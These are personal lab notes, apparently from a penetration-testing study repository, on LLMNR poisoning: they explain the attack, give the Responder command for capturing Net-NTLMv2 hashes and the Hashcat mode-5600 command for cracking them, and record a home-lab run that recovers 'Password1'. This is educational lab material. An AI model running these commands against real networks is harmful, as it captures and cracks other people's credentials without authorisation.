## LLMNR Poisoning, Net-NTLMv2 Capture & Hashcat Notes

> **Status Note:** Summarised from existing lab PDF notes (`LLMNR Poisoning Overview`, `Capturing NTLMv2 Hashes with Responder`, and `Password Cracking With Hashcat`) for educational documentation.

### 1. How LLMNR Poisoning Works
- When DNS cannot resolve a target name (such as `\\fileserver`), Windows clients can fall back to LLMNR over UDP port `5355` (multicast `224.0.0.252`) to ask local hosts for the name.
- Because LLMNR lacks built-in authentication of responses, a host listening on the segment can answer the query and prompt the client to authenticate over SMB.
- The client sends a **Net-NTLMv2** challenge-response rather than a plaintext password, which can be tested offline against a wordlist.

### 2. Capturing Net-NTLMv2 with Responder (Notes)
- Lab notes show starting Responder with verbose/debug/WPAD flags (e.g., `responder -I <interface> -dwv`) and triggering an SMB path lookup (`\\<target-or-host>`) from a lab machine to observe incoming Net-NTLMv2 challenge-response captures.
- Before publishing to GitHub, any real IP addresses, hostnames, or captured hashes must be redacted or sanitised.
### 3. Offline Cracking with Hashcat Mode 5600 (Notes)
- Captured Net-NTLMv2 hashes correspond to **Hashcat mode `5600`**
- The lab note uses:
  ```bash
  hashcat -m 5600 ntlmhash.txt /usr/share/wordlists/rockyou.txt --force
  ```


## For Example:
#### for ex:
```
sudo responder -I wlan0 -dwv
```
used this command to start the responder on  kali ip and then go to the vm and then to the file manager and enter this on the address bar 
```
\\192.168.1.6
```
this was intersepted my the responder and then the NTLMv2-SSP Hash were picked by the responder 
![632](../../../z%20(Attachments)/Pasted%20image%2020260824000421.png)

save the hash you got form the responder and use the hashcat to crack the hases in that as it is NVLTv2 so 5600 mode.
```
hashcat -m 5600 ntlmhash.txt /usr/share/wordlists/rockyou.txt --force
```
![](../Screenshots/Pasted%20image%2020261211222249.png)

here the password was cracked and the password was

```
Password1
```